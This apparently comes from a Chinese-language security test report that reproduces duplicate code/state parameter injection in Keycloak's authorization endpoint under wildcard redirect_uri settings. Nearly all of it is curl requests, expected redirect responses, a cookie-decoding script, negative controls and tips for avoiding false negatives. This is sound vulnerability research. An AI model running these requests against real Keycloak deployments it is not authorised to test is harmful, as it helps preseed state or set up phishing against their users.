# Keycloak wildcard redirect_uri 下 code/state 重复参数注入（fragment + query 双通道）

> 性质：OIDC 授权端点在 **客户端 wildcard redirect_uri** 配置下，对 redirect_uri 内**已存在的 OAuth 响应参数（code/state/error…）既不去重也不拒绝**，302 回跳时把 Keycloak 自己生成的值追加在同一 key 之后 → 回跳 URL 出现重复参数，且验证者预置值位于首值。
> 与 RFC 6749 §3.1「请求/响应参数不得重复出现」不符；此类「回跳参数去重」修复后的预期行为是**直接拒绝**，实测未拒绝（原报告以 CVE-2024-2419 类修复作行为对照，本条未核对 CVE 归属，勿当成本目标的 CVE）。
> 定级：medium（只命中错误分支 error=login_required，未取得 token 获取实证；真实危害取决于 SPA 的回跳参数解析方式）。

## 0. 前置条件

1. 目标部署 Keycloak，授权端点为 legacy 前缀：`/auth/realms/<REALM>/protocol/openid-connect/auth`。
2. 业务 client（如 SPA 用的 public client）注册的 Valid Redirect URI 是**主机级 wildcard**：`https://<SPA_HOST>/*`（任意 path 放行，scheme+host 严格）。
3. 无需任何账号/凭据：`prompt=none` 即走「未登录 → 302 回跳」错误分支，全程零 Cookie。
4. 客户端（执行机）必须直连：`curl --noproxy '*'`（平台 mitm 代理会改写 Location / 改压缩错误体 → 假阴性）。串行 ≥1s。

变量约定：
```
H=https://<keycloak-host>        # 承载 /auth 的主机（可与 SPA 同域）
R=<REALM>                        # 前台 realm（见 /auth/realms/<R>/.well-known/openid-configuration）
C=<client_id>                    # 该 realm 下的 public client（从根路径 JS 的 authority/client_id 处取）
SPA=https://<spa-host>           # 该 client 已注册的 wildcard 主机
```
下文的 `zzq-*` 是验证者可控的标记值，换成任意随机串即可。

## 1. 基线（必做，排除 client/realm 名写错）

```bash
curl -sk --noproxy '*' -D - -o /dev/null -G "https://$H/auth/realms/$R/protocol/openid-connect/auth" \
  --data-urlencode "client_id=$C" \
  --data-urlencode "response_type=code" \
  --data-urlencode "scope=openid" \
  --data-urlencode "redirect_uri=https://$SPA/"
```
判据：`HTTP/2 200` + 下发 `AUTH_SESSION_ID` / `KC_RESTART`（HTML 登录页）。
失败 → realm/client 名错，或该 client 未开 standard flow，先修这里。

## 2. 主判据 A：fragment 通道注入（response_mode=fragment）

```bash
curl -sk --noproxy '*' -D - -o /dev/null -G "https://$H/auth/realms/$R/protocol/openid-connect/auth" \
  --data-urlencode "client_id=$C" \
  --data-urlencode "response_type=code" \
  --data-urlencode "scope=openid" \
  --data-urlencode "prompt=none" \
  --data-urlencode "response_mode=fragment" \
  --data-urlencode "state=zzq-top" \
  --data-urlencode "redirect_uri=https://$SPA/#code=zzq-injected-code&state=zzq9f3a"
```

命中回显（实测形态）：
```
HTTP/2 302, size=0
Location: https://<spa-host>/#code=zzq-injected-code&state=zzq9f3a&error=login_required&state=zzq-top
```
判读：
- 注入的 `code=zzq-injected-code` 与 `state=zzq9f3a` **原样保留**（未被剥离、未被拒绝）；
- Keycloak 自己的 `error=login_required` / `state=zzq-top` **追加在其后**；
- 同一 URL 出现 **两个 state**，验证者值在前（首值）。

变体（同样成立）：
- 只注入 state、不带顶层 state：`Location: https://<spa>/cb#state=zzq9f3a&error=login_required`
- 注入 state 且顶层也带 state：`Location: https://<spa>/cb#state=zzq9f3a&error=login_required&state=zzq-top`

## 3. 主判据 B：query 通道 HPP（默认 response_mode=query）

```bash
curl -sk --noproxy '*' -D - -o /dev/null -G "https://$H/auth/realms/$R/protocol/openid-connect/auth" \
  --data-urlencode "client_id=$C" \
  --data-urlencode "response_type=code" \
  --data-urlencode "scope=openid" \
  --data-urlencode "prompt=none" \
  --data-urlencode "state=zzq-top" \
  --data-urlencode "redirect_uri=https://$SPA/cb?state=aa&state=bb&state=zzq-top"
```

命中回显：
```
HTTP/2 302, size=0
Location: https://<spa-host>/cb?state=aa&state=bb&error=login_required&state=zzq-top
```
→ 三个 state 并存，未被拒绝。
同理 `redirect_uri=https://<spa>/cb?code=zzq-injected-code&state=zzq-top` 时注入 code 也被保留，真实 code 下发时会被追加在同一 key 之后（首值仍为注入值）。

## 4. 阴性对照（不做就是误报）

1) **外域被挡**（证明是 wildcard 超集放行、不是完全不校验）：
```bash
curl -sk --noproxy '*' -D - -o /dev/null -G "https://$H/auth/realms/$R/protocol/openid-connect/auth" \
  --data-urlencode "client_id=$C" --data-urlencode "response_type=code" \
  --data-urlencode "scope=openid" --data-urlencode "prompt=none" \
  --data-urlencode "state=zzq-top" --data-urlencode "response_mode=fragment" \
  --data-urlencode "redirect_uri=https://evil.example/cb#state=zzq9f3a"
# 期望: HTTP/2 400，kcContext summary="Invalid parameter: redirect_uri"
```
2) **干净 fragment 基线**（证明「参数写进 fragment」是 Keycloak 原生行为，不是注入造成的）：
```bash
curl -sk --noproxy '*' -D - -o /dev/null -G "https://$H/auth/realms/$R/protocol/openid-connect/auth" \
  --data-urlencode "client_id=$C" --data-urlencode "response_type=code" \
  --data-urlencode "scope=openid" --data-urlencode "prompt=none" \
  --data-urlencode "state=zzq-top" --data-urlencode "response_mode=fragment" \
  --data-urlencode "redirect_uri=https://$SPA/cb"
# 期望: HTTP/2 302, Location: https://<spa-host>/cb#error=login_required&state=zzq-top
```
3) **并列轴**：`post_logout_redirect_uri` 外域被独立校验挡回 `400 "Invalid redirect uri"` —— 不要把本条扩大成「开放重定向」。

## 5. 持久化侧证：redirect_uri 被原样存进 KC_RESTART

去掉 `prompt=none` 走真实登录页（同一 redirect_uri 形态），取 `Set-Cookie: KC_RESTART=<JWT>`，解中间段 base64url：
```bash
python3 - <<'EOF'
import base64, json
t = "<KC_RESTART 中间段>"
t += "=" * (-len(t) % 4)
o = json.loads(base64.urlsafe_b64decode(t))
for k in ("cid", "pty", "ruri", "act"):
    print(k, "=", o.get(k))
print("notes =", o.get("notes"))
EOF
```
实测 payload 关键字段：
```json
{"cid":"<client_id>","pty":"openid-connect",
 "ruri":"https://<spa-host>/cb#code=zzq-injected-code&state=zzq9f3a",
 "act":"AUTHENTICATE",
 "notes":{"scope":"openid","response_type":"code",
          "redirect_uri":"https://<spa-host>/cb#code=zzq-injected-code&state=zzq9f3a",
          "state":"zzq-top","response_mode":"fragment"}}
```
→ fragment 未被校验剥离，且被作为**登录成功后的落地 URI** 持久保存（同一拼接函数的推断；成功分支未复现）。

## 6. 跨 realm 复核（排除单 client 配置问题）

同一台 Keycloak 常同时挂前台与后台两个 realm（名字形如 Front/Back 或 Public/Internal），各自一个 public client、各自一个 wildcard 主机。**用第二个 realm 再打一遍**，形态一致就说明是 Keycloak 侧通用行为，不是某一处 client 误配：

```bash
REALM2=<第二个 realm>; CLIENT2=<该 realm 的 client_id>; SPA2=https://<该 realm 的 wildcard 主机>
curl -sk --noproxy '*' -D - -o /dev/null -G "https://$H/auth/realms/$REALM2/protocol/openid-connect/auth" \
  --data-urlencode "client_id=$CLIENT2" \
  --data-urlencode "response_type=code" --data-urlencode "scope=openid" \
  --data-urlencode "code_challenge=zzq9f3aAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA" \
  --data-urlencode "code_challenge_method=S256" \
  --data-urlencode "prompt=none" --data-urlencode "response_mode=fragment" \
  --data-urlencode "state=zzq-top" \
  --data-urlencode "redirect_uri=$SPA2/cb#state=zzq9f3a"
# 期望: 302, Location: $SPA2/cb#state=zzq9f3a&error=login_required&state=zzq-top
```
注：带 PKCE 的客户端也能复现，说明 `code_challenge` 的校验与「回跳参数去重」是两条独立路径。

## 7. 放大面：SPA 自己把当前 URL 反射成 redirect_uri

若目标 SPA 用 oidc-client 类库且 `redirect_uri` 由函数派生，务必看一眼构造器：
```js
p = function () {
  var e = new URL(window.location.href);
  return e.searchParams.delete("state"), e.searchParams.delete("session_state"),
         e.searchParams.delete("code"), e.searchParams.delete("id"), e.toString();
};
// 配置：{ client_id: ..., redirect_uri: p(), response_mode: "query" }
```
→ 只删 4 个已知键，**其余 query 与整个 fragment 原样进入 redirect_uri**；配合 wildcard 放行，受害者点的任意带参链接都成为回跳 URL 的可控组成部分（钓鱼入口 / state 预置的投递面）。

## 8. 判读速查表

| 请求 | 期望 | 结论 |
|---|---|---|
| 基线 redirect_uri=https://SPA/ | 200 + AUTH_SESSION_ID | client/realm 有效 |
| redirect_uri=外域 | 400 `Invalid parameter: redirect_uri` | scheme+host 校验在位 |
| redirect_uri=https://SPA/<任意path> | 200 同体积 | 主机级 wildcard（前提成立） |
| redirect_uri=https://SPA/#code=X&state=Y + rm=fragment + prompt=none | 302，Location 同时含 X/Y 与 error/state | **命中** |
| redirect_uri=https://SPA/cb?state=aa&state=bb | 302，Location 三 state | **命中（query HPP）** |
| 干净 redirect_uri + rm=fragment | 302，Location 原生带 #error&state | 阴性对照（排除误判） |
| post_logout_redirect_uri=外域 | 400 `Invalid redirect uri` | 并列轴独立校验 |

## 9. 常见失败原因（假阴性排查）

1. **走了代理**：Location/响应体被改写或压缩 → 必须 `--noproxy '*'`（python 用 `trust_env=False` / `ProxyHandler({})`）。
2. **手写 URL 未编码**：redirect_uri 里的 `#` 必须 `%23`、内部的 `&` 必须 `%26`。裸 `#` 会让后续参数被浏览器/服务端当作 fragment 截断，裸 `&` 会把它拆成顶层参数 → 看起来「注入被剥离」，其实是没进 redirect_uri。推荐 `curl -G --data-urlencode`。
3. **redirect_uri 不是 wildcard**：精确匹配配置下，任何变形都直接 400 `Invalid parameter: redirect_uri`。先跑 §8 的 path 放行测试。
4. **client 未开 standard flow / 是 bearer-only**：基线就是 400 或 401。
5. **带上 `prompt=none` 后命中 200 而不是 302**：说明存在 SSO 会话，回跳会带真实 code；此时不要反复重放（会消耗 code 且产生噪声），改用干净 jar 或新 UA/新会话。
6. **realm 名大小写**：`/auth/realms/<Realm>` 大小写敏感，错则 404 `Realm does not exist`。

## 10. 影响边界（定级依据，勿夸大）

- 本条只证明了**参数注入原语**：重复参数进入回跳 URL、注入值居首、并持久化进认证会话。
- 对「URLSearchParams / `?` 解析取首值」的 SPA：验证者预置的 state/code 会先于真实值被读走 → 典型表现是**登录失败**（state 不匹配）或**钓鱼前置**（诱导用户点带的参链接）。
- 未取得 token 获取实证（真正的 code 交换仍由 Keycloak 签发，攻击者拿不到），故 **medium**。
- 想升级危害，需再找：SPA 侧 state 校验缺失 / 回跳后把 fragment 内容写入 DOM / 与 wildcard 子域被控组合。